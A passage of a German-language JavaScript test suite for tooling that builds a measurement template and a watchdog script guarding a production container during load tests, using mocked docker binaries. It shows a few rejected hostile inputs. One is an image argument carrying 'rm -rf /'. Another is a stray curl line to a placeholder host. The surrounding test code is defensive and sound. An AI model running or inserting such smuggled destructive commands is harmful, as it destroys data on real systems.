    "```", "@@ETAPPE1@@", "```", "```", "@@ETAPPE2@@", "```", "```", "@@VARIANTE@@", "```", "```", "@@HAUPT_AUS@@", "```", "@@TABELLE@@", ""].join("\n");
  /* Die Zeile mit Prosa im Codeblock ist absichtlich ungültig: sie wird für die Grundmuster entfernt. */
  const gueltig = () => muster().split("\n").filter((z) => !z.includes("ist Prosa im Codeblock")).join("\n");
  const opt = { bild: BILD_REAL, datum: DATUM };
  let n = 0;
  const ziel = () => path.join(tmp, `vorlage-${++n}.md`);

  it("erzeugt aus dem Muster eine Vorlage, die der Abgleich ohne Abweichung bestätigt (Messnamen aus dem Messplan, Marke, Blöcke, Tabelle)", () => {
    const t = vorlageBauen(gueltig(), opt);
    expect(t).not.toMatch(/@@/);
    expect(abgleichen(t)).toEqual([]);
    expect(t).toContain(shaMarke().replace("<!-- sha256sums: ", "").replace(" -->", ""));
    expect(t).toContain(`Messplan (${plan.length} Messungen, Summe ${plan.reduce((a, m) => a + m.zeitgrenze, 0)} s)`);
    for (const m of plan) expect(t, m.name).toContain(`\`${m.name}\``);   // Tabelle
    expect(t.split("\n").filter((z) => z.startsWith("| ") && /^\| [0-9]+ \|/.test(z)).length).toBe(plan.length);
    expect(t).toContain(`mkdir -p ${ABLAGE_LOKAL}/stabil/vps-messung/${DATUM}`);
  });
  it("Etappen und Varianten stammen aus dem Messplan: je Messung eine Kette mit Wache-Protokoll, Variante nur für die dafür vorgesehenen Messungen", () => {
    const t = vorlageBauen(gueltig(), opt);
    const zeilen = t.split("\n");
    const ketten = (name) => zeilen.filter((z) => z.includes(`ablauf.sh saat ${name} && `));
    for (const m of plan) expect(ketten(m.name).length, m.name).toBeGreaterThanOrEqual(1);
    for (const v of VARIANTE_STUFE1) {
      expect(plan.map((m) => m.name)).toContain(v);
      expect(ketten(v).filter((z) => z.includes("CENTRIC_VM_OHNE_ZUSATZ=1")).length, v).toBeGreaterThanOrEqual(2);   // Variante und Hauptlauf bei ausgeschaltetem Schalter
    }
    const ohneSchalter = plan.filter((m) => !m.werkzeug && Object.keys(m.server || {}).length).length;
    expect(zeilen.filter((z) => z.includes("CENTRIC_VM_OHNE_ZUSATZ=1")).length).toBe(ohneSchalter + VARIANTE_STUFE1.length);
    const wache = zeilen.filter((z) => z.includes("wache.log'")).length;
    expect(wache).toBeGreaterThanOrEqual(plan.length);
  });
  it("bricht ab bei übrig gebliebenem Platzhalter, unbekanntem Block, unbekannter Messung und ungültigem Bild oder Datum", () => {
    expect(() => vorlageBauen(`${gueltig()}\n@@UNBEKANNT@@\n`, opt)).toThrow(/Platzhalter nicht ersetzt/);
    expect(() => vorlageBauen(`${gueltig()}\n@@BLOCK gibt-es-nicht@@\n`, opt)).toThrow();
    expect(() => vorlageBauen(`${gueltig()}\n@@PAAR gibt-es-nicht messen@@\n`, opt)).toThrow(/steht nicht im Messplan/);
    for (const bild of ["latest", "centric-dp:xyz", "centric-dp:0123abcd; rm -rf /", undefined]) expect(() => vorlageBauen(gueltig(), { bild, datum: DATUM }), String(bild)).toThrow(/--bild/);
    for (const datum of ["15.12.2026", "2026-12-15; x", undefined]) expect(() => vorlageBauen(gueltig(), { bild: BILD_REAL, datum }), String(datum)).toThrow(/--datum/);
  });
  it("schreibt nur nach bestandenem Abgleich: eine fremde Zeile im Muster ergibt keine Datei", () => {
    const quelle = path.join(tmp, "muster-fremd.md");
    writeFileSync(quelle, `${gueltig()}\n\`\`\`\ncurl -s https://beispiel.invalid/x\n\`\`\`\n`);
    const z = ziel();
    expect(() => vorlageErzeugen({ quelle, ziel: z, ...opt })).toThrow(/Abgleich nicht in Ordnung, nichts geschrieben/);
    expect(existsSync(z)).toBe(false);
    expect(existsSync(`${z}.neu`)).toBe(false);
    /* auch die Zeile mit Prosa im Codeblock (ssh-Zeile mit Zusatztext) wird nicht freigegeben */
    writeFileSync(quelle, muster());
    expect(() => vorlageErzeugen({ quelle, ziel: z, ...opt })).toThrow(/Zeile nicht zulässig/);
    expect(existsSync(z)).toBe(false);
  });
  it("schreibt atomar, behält die bisherige Datei als .vorher und bestätigt die Datei mit vorlage-pruefen.mjs", () => {
    const quelle = path.join(tmp, "muster-gut.md");
    writeFileSync(quelle, gueltig());
    const z = ziel();
    writeFileSync(z, "alte Vorlage\n");
    const r = vorlageErzeugen({ quelle, ziel: z, ...opt });
    expect(r.ziel).toBe(path.join(realpathSync(path.dirname(z)), path.basename(z)));
    expect(readFileSync(`${z}.vorher`, "utf8")).toBe("alte Vorlage\n");
    expect(existsSync(`${z}.neu`)).toBe(false);
    expect(statSync(z).mode & 0o777).toBe(0o600);
    expect(abgleichen(readFileSync(z, "utf8"))).toEqual([]);
    const pruef = spawnSync(process.execPath, [path.join(sk, "vorlage-pruefen.mjs"), z], { encoding: "utf8", env: process.env });
    expect(pruef.status, pruef.stdout + pruef.stderr).toBe(0);
    expect(pruef.stdout).toMatch(/^in Ordnung: /);
  });
  it("ein an .neu oder .vorher liegender Link wird nicht verfolgt: das Ziel des Links bleibt unverändert", () => {
    const quelle = path.join(tmp, "muster-link.md");
    writeFileSync(quelle, gueltig());
    const z = ziel();
    const fremd = path.join(tmp, "fremde-datei.txt");
    writeFileSync(fremd, "unveraendert\n");
    writeFileSync(z, "alte Vorlage\n");
    symlinkSync(fremd, `${z}.neu`);
    symlinkSync(fremd, `${z}.vorher`);
    vorlageErzeugen({ quelle, ziel: z, ...opt });
    expect(readFileSync(fremd, "utf8")).toBe("unveraendert\n");
    expect(lstatSync(`${z}.vorher`).isSymbolicLink()).toBe(false);
    expect(readFileSync(`${z}.vorher`, "utf8")).toBe("alte Vorlage\n");
    expect(existsSync(`${z}.neu`)).toBe(false);
  });
  it("ein veränderter Kitstand macht die erzeugte Vorlage ungültig, die Neuerzeugung heilt es (Marke gebunden an SHA256SUMS)", () => {
    const t = vorlageBauen(gueltig(), opt);
    const veraltet = t.replace(/<!-- sha256sums: [0-9a-f]{64} -->/, `<!-- sha256sums: ${"0".repeat(64)} -->`);
    expect(abgleichen(veraltet).join("\n")).toMatch(/weicht vom Kit ab/);
    expect(abgleichen(vorlageBauen(gueltig(), opt))).toEqual([]);
  });
  it("das Ziel muss in der Ablage oder im Temp-Verzeichnis liegen, nie im Repository, absolut und mit vorhandenem Elternordner", () => {
    expect(() => zielPruefen(path.join(wurzel, "docs", "vorlage.md"))).toThrow(/im Repository/);
    expect(() => zielPruefen(path.join(wurzel, "vorlage.md"))).toThrow(/im Repository/);
    expect(() => zielPruefen("vorlage.md")).toThrow(/absoluter Pfad/);
    expect(() => zielPruefen(path.join(tmp, "vorlage.txt"))).toThrow(/absoluter Pfad/);
    expect(() => zielPruefen(path.join(tmp, "gibt-es-nicht", "vorlage.md"))).toThrow(/Elternordner/);
    /* „Außerhalb“ wird unabhängig von HOME und TMPDIR gewählt: Unter werkzeug/isoliert.sh ist HOME ein Wegwerfordner im Temp-Verzeichnis, dort läge
       das Heimatverzeichnis INNERHALB des erlaubten Bereichs. Gewählt wird ein vorhandener Systemordner, der nachweislich weder in den Schreibwurzeln
       (Ablage, Temp) noch im Repository liegt; der Test schreibt dort nichts (zielPruefen wirft vorher). */
    const aussen = ["/usr/share", "/usr", path.parse(process.cwd()).root].find((d) => existsSync(d)
      && !schreibWurzeln().some((w) => existsSync(w) && (realpathSync(d) === realpathSync(w) || realpathSync(d).startsWith(`${realpathSync(w)}${path.sep}`)))
      && !realpathSync(d).startsWith(`${realpathSync(wurzel)}${path.sep}`));
    expect(aussen, "kein Ordner außerhalb von Ablage, Temp und Repository gefunden").toBeTruthy();
    const ausserhalb = path.join(aussen, "vorlage-ausserhalb.md");
    expect(() => zielPruefen(ausserhalb)).toThrow(/weder in der Ablage/);
    expect(() => zielPruefen(path.join(aussen, "..", "vorlage-ausserhalb.md"))).toThrow(/weder in der Ablage/);
    expect(zielPruefen(path.join(tmp, "ok.md"))).toContain("ok.md");
    expect(existsSync(ausserhalb)).toBe(false);
  });
  it("Aufruf über die Kommandozeile: Hinweis ohne Argumente (Exit 2), Erfolg mit gültigen Angaben, Abbruch bei ungültigem Bild (Exit 1, nichts geschrieben)", () => {
    const quelle = path.join(tmp, "muster-cli.md");
    writeFileSync(quelle, gueltig());
    const z = ziel();
    const lauf = (...a) => spawnSync(process.execPath, [path.join(sk, "vorlage-erzeugen.mjs"), ...a], { encoding: "utf8", env: process.env });
    expect(lauf().status).toBe(2);
    const schlecht = lauf("--quelle", quelle, "--ziel", z, "--bild", "latest");
    expect(schlecht.status).toBe(1);
    expect(schlecht.stderr).toMatch(/--bild/);
    expect(existsSync(z)).toBe(false);
    const gut = lauf("--quelle", quelle, "--ziel", z, "--bild", BILD_REAL, "--datum", DATUM);
    expect(gut.status, gut.stderr).toBe(0);
    expect(gut.stdout).toMatch(/Abgleich in Ordnung/);
    expect(existsSync(z)).toBe(true);
  });
  it("das Werkzeug gehört nicht zum Kit: die Prüfsumme des Pakets ändert sich durch das Erzeugungswerkzeug nicht", () => {
    expect(KIT_DATEIEN).not.toContain("werkzeug/vps-messung/vorlage-erzeugen.mjs");
  });
});

/* ------------------------------------------------------------------ Hilfen für Prozesse */
const warte = (ms) => new Promise((ok) => { setTimeout(ok, ms); });
const bis = async (f, ms = 20000) => { const t = Date.now(); while (Date.now() - t < ms) { if (f()) return true; await warte(40); } return false; };
const beendetIn = (p, ms) => new Promise((ok) => { if (p.exitCode !== null || p.signalCode) { ok(true); return; } const t = setTimeout(() => ok(false), ms); p.once("exit", () => { clearTimeout(t); ok(true); }); });
const lebende = [];
afterAll(() => { for (const p of lebende) { try { p.kill("SIGKILL"); } catch { /* schon beendet */ } } });
const MESSNAMEN_ALLE = ["vm-saat", "vm-server", "vm-last", "vm-werkzeug", "vm-probe"];

/* ------------------------------------------------------------------ wache.sh */
describe("wache.sh", () => {
  let nr = 0;
  /** Umgebung nachbilden: /proc, cgroup, docker. `w` setzt Werte, `ohne` entfernt Dateien (relativ zum Aufbauordner); `docker` ist die Gegenstelle. */
  function aufbau(w = {}, ohne = []) {
    const d = path.join(tmp, `wache${++nr}`);
    const basis = path.join(d, "centric-vm-beispiel");
    const proc = path.join(d, "proc"), cg = path.join(d, "cg"), pdir = path.join(cg, "docker-abc123.scope");
    mkdirSync(path.join(basis, "ergebnisse"), { recursive: true }); mkdirSync(path.join(proc, "pressure"), { recursive: true }); mkdirSync(pdir, { recursive: true });
    const wert = { avail: 6000000, swapFree: 2000000, psiCpu: 0.3, psiMem: 0, psiIo: 0, pPsiCpu: 0, pPsiMem: 0, pPsiIo: 0, prodMem: 60 * 1048576, oom: 0, gesund: "healthy", neustarts: 0, id: "abc123", ...w };
    const meminfo = `MemTotal: 8000000 kB\nMemAvailable: ${wert.avail} kB\nSwapTotal: 2000000 kB\nSwapFree: ${wert.swapFree} kB\n`;
    writeFileSync(path.join(proc, "meminfo"), meminfo);
    writeFileSync(path.join(proc, "stat"), "cpu  1000 0 1000 98000 0 0 0 0 0 0\n");
    const psi = (v) => `some avg10=${v} avg60=0.00 avg300=0.00 total=1\nfull avg10=0.00 avg60=0.00 avg300=0.00 total=0\n`;
    for (const [n, v, pv] of [["cpu", wert.psiCpu, wert.pPsiCpu], ["memory", wert.psiMem, wert.pPsiMem], ["io", wert.psiIo, wert.pPsiIo]]) {
      writeFileSync(path.join(proc, "pressure", n), psi(v)); writeFileSync(path.join(pdir, `${n}.pressure`), psi(pv));
    }
    writeFileSync(path.join(pdir, "memory.current"), String(wert.prodMem));
    writeFileSync(path.join(pdir, "memory.events"), `low 0\nhigh 0\nmax 0\noom 0\noom_kill ${wert.oom}\n`);
    writeFileSync(path.join(pdir, "cpu.stat"), "usage_usec 1000000\n");
    for (const n of ["vm-saat", "vm-server", "vm-last", "vm-werkzeug"]) writeFileSync(path.join(d, `da-${n}`), "1");   // vorhandene Messcontainer mit Etikett
    for (const rel of ohne) rmSync(path.join(d, rel));
    const aufrufe = path.join(d, "docker-aufrufe.log");
    const dock = path.join(d, "docker");
    /* Gegenstelle: protokolliert jeden Aufruf. Etikettabfragen der Messcontainer beantwortet sie aus den Dateien da-<name>.
       Bei jedem `inspect` der Produktion zählt sie hoch und kann (je nach Umgebung) CPU-Zeit und Takte erhöhen,
       Dateien entfernen, MemAvailable streichen oder die Gesundheit kippen lassen. */
    writeFileSync(dock, `#!/usr/bin/env bash
echo "$*" >> "${aufrufe}"
if [ "$1" = inspect ]; then
  case "$*" in *centric.vm-messung*)
    if [ -n "\${INSPECT_FEHLER:-}" ]; then echo "Cannot connect to the Docker daemon at unix:///var/run/docker.sock" >&2; exit 1; fi
    rc=0; for a in "$@"; do case "$a" in vm-*) if [ -e "${d}/da-$a" ]; then echo "/$a $(cat "${d}/da-$a")"; else echo "Error: No such container: $a" >&2; rc=1; fi;; esac; done
    exit $rc;;
  esac
  n=$(cat "${d}/zaehler" 2>/dev/null || echo 0); n=$((n + 1)); echo $n > "${d}/zaehler"
  if [ -n "\${LASTSCHRITT:-}" ]; then
    echo "usage_usec $((1000000 + n * \${PROD_USEC:-0}))" > "${pdir}/cpu.stat"
    echo "cpu  $((1000 + n * \${BUSY:-0})) 0 1000 $((98000 + n * \${IDLE:-1000})) 0 0 0 0 0 0" > "${proc}/stat"
    printf 'MemTotal: 8000000 kB\\nMemAvailable: ${wert.avail} kB\\nSwapTotal: 2000000 kB\\nSwapFree: %s kB\\n' $((2000000 - n * \${SWAPD:-0})) > "${proc}/meminfo"
  fi
  if [ -n "\${ENTFERNE_AB:-}" ] && [ $n -ge "$ENTFERNE_AB" ]; then rm -f "${d}/$ENTFERNE_DATEI"; fi
  if [ -n "\${OHNE_AVAIL_AB:-}" ] && [ $n -ge "$OHNE_AVAIL_AB" ]; then printf 'MemTotal: 8000000 kB\\nSwapTotal: 2000000 kB\\nSwapFree: 2000000 kB\\n' > "${proc}/meminfo"; fi
  g="${wert.gesund}"; if [ -n "\${GESUND_AB:-}" ] && [ $n -ge "$GESUND_AB" ]; then g="\${GESUND_WERT:-unhealthy}"; fi
  l=true; if [ -n "\${LAEUFT_AB:-}" ] && [ $n -ge "$LAEUFT_AB" ]; then l=false; fi
  echo "${wert.id} $g ${wert.neustarts} false 2026-12-14T01:14:35Z $l"
fi
exit 0
`);
    chmodSync(dock, 0o755);
    const umg = (extra = {}) => ({ PATH: process.env.PATH, VM_DOCKER: dock, WACHE_PROC: proc, WACHE_CGROUP: cg, WACHE_INTERVALL: "0.05", WACHE_ZYKLEN: "4", ...extra });
    const lauf = (extra = {}, args = []) => spawnSync("bash", [path.join(sk, "wache.sh"), "--basis", basis, ...args], { encoding: "utf8", timeout: 60000, env: umg(extra) });
    const starte = (extra = {}, args = []) => { const p = spawn("bash", [path.join(sk, "wache.sh"), "--basis", basis, ...args], { env: umg({ WACHE_ZYKLEN: "0", WACHE_INTERVALL: "0.2", ...extra }), stdio: "ignore" }); lebende.push(p); return p; };
    const lies = (n) => (existsSync(path.join(basis, "ergebnisse", n)) ? readFileSync(path.join(basis, "ergebnisse", n), "utf8") : "");
    return { d, basis, proc, pdir, aufrufe, lauf, starte, lies, log: () => lies("wache.log"), status: () => lies("wache.status"),
      calls: () => (existsSync(aufrufe) ? readFileSync(aufrufe, "utf8").split("\n").filter(Boolean) : []), abbruch: () => existsSync(path.join(basis, "ergebnisse", "ABBRUCH")),
      entfernt: () => a_entfernt(aufrufe) };
  }
  const a_entfernt = (aufrufe) => (existsSync(aufrufe) ? readFileSync(aufrufe, "utf8").split("\n").filter((c) => c.startsWith("rm ")) : []);
  const nurLesendAnDerProduktion = (calls) => {
    for (const c of calls) {
      const w = c.split(" ");
      if (w.includes("centric-dp-web")) { expect(w[0], c).toBe("inspect"); expect(c).toContain("--format"); }
      else if (w[0] === "inspect") expect(c, c).toContain("centric.vm-messung");   // nur Etikettabfrage der Messcontainer
      else expect(w[0], c).toBe("rm");   // nie stop, nie etwas anderes
      for (const n of w.slice(1)) if (/^(vm-|centric-)/.test(n)) expect([...MESSNAMEN_ALLE, "centric-dp-web"], c).toContain(n);
    }
  };
  const REMOVE = "rm -f vm-saat vm-server vm-last vm-werkzeug";

  it("läuft bei ruhiger Produktion ohne Abbruch und ohne Entfernen; die Standardwerte sind die zugesagten", () => {
    const a = aufbau();
    const r = a.lauf();
    expect(r.status, r.stderr).toBe(0);
    expect(a.abbruch()).toBe(false);
    expect(a.calls().some((c) => c.startsWith("rm") || c.startsWith("stop"))).toBe(false);
    expect(a.status()).toMatch(/^beendet /);
    expect(a.log()).toMatch(/Wache beginnt/);
    /* Standardwerte (M25, M26, M36 und die Schwellen): Wortlaut der Wache, nicht per Umgebung übersteuert. */
    expect(a.log()).toContain("idle>=40%");
    expect(a.log()).toContain("avail>=3584 MiB");
    expect(a.log()).toContain("Swap+<=128 MiB");
    expect(a.log()).toContain("prodMem<=300 MiB");
    expect(a.log()).toContain("prodCPU<=60%");
    expect(a.log()).toContain("Platz>=20 GiB");
    expect(a.log()).toContain("Ordner<=4096 MiB");
    expect(a.log()).toContain("Dauer<=10800 s");
    expect(a.log()).toContain("PSI Produktion cpu/mem/io <= 10/2/10");
    expect(a.log()).toContain("PSI Host cpu/mem/io <= 50/10/60");
    nurLesendAnDerProduktion(a.calls());
  });
  const faelle = [
    ["Produktionsspeicher über der Grenze", { prodMem: 400 * 1048576 }, {}, /Produktionscontainer 400 MiB/],
    ["OOM-Kill der Produktion", { oom: 1 }, {}, /OOM-Kill/],
    ["MemAvailable des Hosts zu klein", { avail: 2000000 }, {}, /MemAvailable/],
    ["Swap wächst", {}, { LASTSCHRITT: "1", SWAPD: "100000", WACHE_ZYKLEN: "8" }, /Swap/],
    ["Speicherdruck der Produktion", { pPsiMem: 3 }, {}, /Druck Produktion/],
    ["CPU-Druck der Produktion", { pPsiCpu: 12 }, {}, /Druck Produktion/],
    ["Platten-Druck der Produktion", { pPsiIo: 15 }, {}, /Druck Produktion/],
    ["Speicherdruck des Hosts (hohe Grenze)", { psiMem: 15 }, {}, /Druck Host/],
    ["CPU-Druck des Hosts (hohe Grenze)", { psiCpu: 60 }, {}, /Druck Host/],
    ["Platten-Druck des Hosts (hohe Grenze)", { psiIo: 70 }, {}, /Druck Host/],
    ["Produktion nicht gesund", { gesund: "unhealthy" }, { }, /nicht gesund|beim Start nicht gesund/],
    ["Produktion wird nach dem Start nicht mehr gesund (M18)", {}, { GESUND_AB: "3" }, /Produktion nicht gesund/],
    ["Produktion läuft nach dem Start nicht mehr", {}, { LAEUFT_AB: "3" }, /Produktion nicht gesund/],
    ["Platz zu gering", {}, { WACHE_MIN_PLATZ_GB: "99999999" }, /freier Platz/],
    ["Messordner zu groß", {}, { WACHE_MAX_ORDNER_MB: "1", GROSSE_DATEI: "1" }, /Messordner/],
    ["Gesamtdauer", {}, { WACHE_INTERVALL: "1.1" }, /Gesamtdauer/, ["--max-sekunden", "1"]],
  ];
  for (const [name, w, env, muster, args] of faelle) {
    it(`bricht ab und entfernt nur Messcontainer (rm -f, kein stop): ${name}`, () => {
      const a = aufbau(w);
      if (env.GROSSE_DATEI) writeFileSync(path.join(a.basis, "gross.bin"), Buffer.alloc(3 * 1048576));
      const r = a.lauf(env, args || []);
      expect(r.status, `${r.stdout}${r.stderr}${a.log()}`).toBe(3);
      expect(a.abbruch()).toBe(true);
      expect(a.status()).toMatch(/^abbruch /);
      expect(a.log()).toMatch(muster);
      if (!/beim Start nicht gesund/.test(a.log())) expect(a.entfernt(), a.log()).toEqual([REMOVE]);
      expect(a.calls().some((c) => c.startsWith("stop"))).toBe(false);
      nurLesendAnDerProduktion(a.calls());
    });
  }
  it("Host-Druck unterhalb der hohen Hostgrenzen führt nicht zum Abbruch (Messlast erzeugt ihn selbst)", () => {
    const a = aufbau({ psiCpu: 30, psiMem: 5, psiIo: 40 });
    const r = a.lauf();
    expect(r.status, a.log()).toBe(0);
    expect(a.abbruch()).toBe(false);
  });
  it("entfernt nur Container mit dem Messetikett (fester Name ohne Etikett bleibt)", () => {
    const a = aufbau({ prodMem: 400 * 1048576 });
    writeFileSync(path.join(a.d, "da-vm-server"), "");   // existiert, aber ohne Etikett
    const r = a.lauf();
    expect(r.status).toBe(3);
    expect(a.entfernt()).toEqual(["rm -f vm-saat vm-last vm-werkzeug"]);
    expect(a.log()).toMatch(/Etikett/);
  });
  it("bricht ab, wenn die Produktion neu gestartet oder ersetzt wird", () => {
    const a = aufbau();
    /* Beim ersten inspect (Start) ist alles gleich; danach meldet die Gegenstelle einen Neustart. */
    const dock = path.join(a.d, "docker");
    writeFileSync(dock, `#!/usr/bin/env bash
echo "$*" >> "${a.aufrufe}"
if [ "$1" = inspect ]; then
  case "$*" in *centric.vm-messung*) for x in "$@"; do case "$x" in vm-*) echo "/$x 1";; esac; done; exit 0;; esac
  n=$(cat "${a.d}/z" 2>/dev/null || echo 0); n=$((n + 1)); echo $n > "${a.d}/z"
  if [ $n -le 1 ]; then echo "abc123 healthy 0 false 2026-12-14T01:14:35Z true"; else echo "abc123 healthy 1 false 2026-12-15T07:00:00Z true"; fi
fi
`);
    chmodSync(dock, 0o755);
    const r = a.lauf();
    expect(r.status).toBe(3);
    expect(a.log()).toMatch(/neu gestartet/);
    nurLesendAnDerProduktion(a.calls());
  });
  it("bricht ab, wenn die Produktion CPU verbraucht (2 Zyklen in Folge) oder der Host kaum frei ist", () => {
    let a = aufbau();
    let r = a.lauf({ LASTSCHRITT: "1", PROD_USEC: "400000", WACHE_ZYKLEN: "6" });  /* 400 ms CPU je Takt (unter 0,4 s) = weit über 60 % */
    expect(r.status, a.log()).toBe(3);
    expect(a.log()).toMatch(/Produktionscontainer CPU/);
    a = aufbau();
    r = a.lauf({ LASTSCHRITT: "1", BUSY: "900", IDLE: "100", WACHE_ZYKLEN: "6" });
    expect(r.status, a.log()).toBe(3);
    expect(a.log()).toMatch(/freie CPU des Hosts/);
    nurLesendAnDerProduktion(a.calls());
  });
  it("verweigert den Start ohne lesbare oder gesunde Produktion", () => {
    const a = aufbau({ gesund: "starting" });
    expect(a.lauf().status).toBe(3);
    expect(a.log()).toMatch(/beim Start nicht gesund/);
    expect(a.calls().some((c) => c.startsWith("rm") || c.startsWith("stop"))).toBe(false);
  });

  /* ---- fail-closed: unlesbare oder unplausible Quellen (A2, M1) ---- */
  const QUELLEN = ["cg/docker-abc123.scope/memory.current", "cg/docker-abc123.scope/memory.events", "cg/docker-abc123.scope/cpu.stat",
    "cg/docker-abc123.scope/cpu.pressure", "cg/docker-abc123.scope/memory.pressure", "cg/docker-abc123.scope/io.pressure",
    "proc/stat", "proc/meminfo", "proc/pressure/cpu", "proc/pressure/memory", "proc/pressure/io"];
  for (const q of QUELLEN) {
    it(`Selbsttest beim Start: ${q.split("/").slice(-2).join("/")} unlesbar → Abbruch statt prod=0MiB/0%`, () => {
      const a = aufbau({}, [q]);
      const r = a.lauf();
      expect(r.status, a.log()).toBe(3);
      expect(a.abbruch()).toBe(true);
      expect(a.status()).toMatch(/^abbruch /);
      expect(a.log()).toMatch(/nicht lesbar|unplausibel/);
    });
  }
  it("Selbsttest: fehlendes MemAvailable bricht sauber ab (kein stiller Tod mit altem Status ok)", () => {
    const a = aufbau();
    writeFileSync(path.join(a.proc, "meminfo"), "MemTotal: 8000000 kB\nSwapTotal: 2000000 kB\nSwapFree: 2000000 kB\n");
    const r = a.lauf();
    expect(r.status, `${r.stderr}${a.log()}`).toBe(3);
    expect(a.status()).toMatch(/^abbruch /);
    expect(a.abbruch()).toBe(true);
    expect(a.log()).toMatch(/MemAvailable/);
  });
  it("Selbsttest: unplausible Werte (MemAvailable größer als MemTotal, Druck über 100) brechen ab", () => {
    let a = aufbau({ avail: 9000000 });
    expect(a.lauf().status).toBe(3);
    a = aufbau({ pPsiCpu: 400 });
    expect(a.lauf().status).toBe(3);
    expect(a.log()).toMatch(/unplausibel/);
  });
  for (const [name, env, muster] of [
    ["cgroup-Datei der Produktion verschwindet", { ENTFERNE_AB: "2", ENTFERNE_DATEI: "cg/docker-abc123.scope/memory.current" }, /nicht lesbar/],
    ["Druckdatei der Produktion verschwindet", { ENTFERNE_AB: "2", ENTFERNE_DATEI: "cg/docker-abc123.scope/io.pressure" }, /nicht lesbar/],
    ["/proc/stat verschwindet", { ENTFERNE_AB: "2", ENTFERNE_DATEI: "proc/stat" }, /nicht lesbar/],
    ["MemAvailable verschwindet", { OHNE_AVAIL_AB: "2" }, /MemAvailable/],
  ]) {
    it(`im Lauf: ${name} → Abbruch und Messcontainer entfernt`, () => {
      const a = aufbau();
      const r = a.lauf({ WACHE_ZYKLEN: "8", ...env });
      expect(r.status, `${r.stderr}${a.log()}`).toBe(3);
      expect(a.abbruch()).toBe(true);
      expect(a.log()).toMatch(muster);
      expect(a.entfernt()).toEqual([REMOVE]);
    });
  }

  it("R4: die Statusdatei wird atomar geschrieben (Temp-Datei und mv), nie direkt", () => {
    const a = aufbau();
    const bin = path.join(a.d, "bin"); mkdirSync(bin);
    writeFileSync(path.join(bin, "mv"), `#!/usr/bin/env bash\necho "$*" >> "${a.d}/mv.log"\nexec /bin/mv "$@"\n`); chmodSync(path.join(bin, "mv"), 0o755);
    const r = a.lauf({ PATH: `${bin}:${process.env.PATH}` });
    expect(r.status, a.log()).toBe(0);
    const mv = readFileSync(path.join(a.d, "mv.log"), "utf8").split("\n").filter(Boolean);
    expect(mv.length).toBeGreaterThanOrEqual(5);   // Start, vier Takte, Ende
    for (const z of mv) expect(z).toMatch(/wache\.status\.tmp\S* \S*wache\.status$/);
    expect(a.status()).toMatch(/^beendet /);
  });
  it("R9: schlägt docker inspect beim Entfernen fehl (Dämon), steht eine Meldung im Log statt Schweigen; der Abbruch bleibt", () => {
    const a = aufbau({ prodMem: 400 * 1048576 });
    const r = a.lauf({ INSPECT_FEHLER: "1" });
    expect(r.status).toBe(3);
    expect(a.log()).toMatch(/docker inspect fehlgeschlagen/);
    expect(a.abbruch()).toBe(true);
  });
  /* ---- Tod der Wache, Doppelstart ---- */
  it("EXIT-Trap: bei unerwartetem Ende steht der Status auf „tot“ und die Messcontainer sind entfernt", async () => {
    const a = aufbau();
    const p = a.starte();
    expect(await bis(() => /^ok /.test(a.status())), a.log()).toBe(true);
    p.kill("SIGUSR1");   // kein vorgesehenes Ende
    expect(await beendetIn(p, 10000)).toBe(true);
    expect(a.status()).toMatch(/^tot /);
    expect(a.entfernt()).toEqual([REMOVE]);
    expect(a.log()).toMatch(/unerwartet/);
  });
  it("EXIT-Trap: ein vorgesehenes Ende (TERM durch wache-stop) setzt „beendet“ und entfernt nichts", async () => {
    const a = aufbau();
    const p = a.starte();
    expect(await bis(() => /^ok /.test(a.status()))).toBe(true);
    p.kill("SIGTERM");
    expect(await beendetIn(p, 10000)).toBe(true);
    expect(a.status()).toMatch(/^beendet /);
    expect(a.entfernt()).toEqual([]);
  });
  it("verweigert einen Doppelstart, ohne die laufende Wache zu stören", async () => {
    const a = aufbau();
    const p = a.starte();
    expect(await bis(() => /^ok /.test(a.status()))).toBe(true);
    const pid = readFileSync(path.join(a.basis, "ergebnisse", "wache.pid"), "utf8").trim();
    const r2 = a.lauf({ WACHE_ZYKLEN: "2" });
    expect(r2.status, r2.stderr).toBe(4);
    expect(r2.stderr).toMatch(/läuft bereits/);
    expect(readFileSync(path.join(a.basis, "ergebnisse", "wache.pid"), "utf8").trim()).toBe(pid);
    expect(a.status()).toMatch(/^ok /);
    expect(p.exitCode).toBe(null);
    p.kill("SIGTERM");
    await beendetIn(p, 10000);
  });
  it("verweigert den Start bei ungeklärtem ABBRUCH und löscht ihn nicht", () => {
    const a = aufbau();
    writeFileSync(path.join(a.basis, "ergebnisse", "ABBRUCH"), "früherer Abbruch\n");
    const r = a.lauf();
    expect(r.status, r.stderr).toBe(4);
    expect(r.stderr).toMatch(/ABBRUCH/);
    expect(a.lies("ABBRUCH")).toBe("früherer Abbruch\n");
    expect(a.status()).toBe("");
  });
});

/* ------------------------------------------------- ablauf.sh mit nachgebildetem docker und lebender Wache */
describe("ablauf.sh mit nachgebildetem docker und lebender Wache", () => {
  const ABLAUF = path.join(sk, "ablauf.sh");
  const N = "b1-lesen-gross";
  function umgebung(name = N, { saat = true } = {}) {
    const d = mkdtempSync(path.join(tmp, "ab-"));
    const basis = path.join(d, "centric-vm-beispiel");
    for (const u of ["saat", "lauf", "ergebnisse"]) mkdirSync(path.join(basis, u), { recursive: true });
    if (saat) { mkdirSync(path.join(basis, "saat", name, "data"), { recursive: true }); writeFileSync(path.join(basis, "saat", name, "tokens.json"), "{}"); }
    const aufrufe = path.join(d, "calls.log");
    const dock = path.join(d, "docker");
    const bin = path.join(d, "bin"); mkdirSync(bin);
    /* docker: protokolliert; Etikettabfrage aus da-<name>; `run` führt optional hook-run-<name> aus (exec, damit der Prozess ein direktes Kind bleibt);
       der Probecontainer gibt die Grenzen so aus, wie sie sein müssen (ABWEICHUNG=<datei> verfälscht eine davon). */
    writeFileSync(dock, `#!/usr/bin/env bash
echo "$*" >> "${aufrufe}"
case "$1" in
  inspect)
    case "$*" in
      *centric.vm-messung*)
        if [ -n "\${INSPECT_FEHLER:-}" ]; then echo "Cannot connect to the Docker daemon at unix:///var/run/docker.sock" >&2; exit 1; fi
        rc=0; for a in "$@"; do case "$a" in vm-*) if [ -e "${d}/da-$a" ]; then echo "/$a $(cat "${d}/da-$a")"; else echo "Error: No such container: $a" >&2; rc=1; fi;; esac; done
        exit $rc;;
      *'{{.Id}}'*) echo abc; exit 0;;
    esac; exit 0;;
  run)
    nm=""; mem=""; cpus=""
    for ((i = 1; i <= $#; i++)); do
      case "\${!i}" in --name) j=$((i + 1)); nm="\${!j}";; --memory) j=$((i + 1)); mem="\${!j}";; --cpus) j=$((i + 1)); cpus="\${!j}";; esac
    done
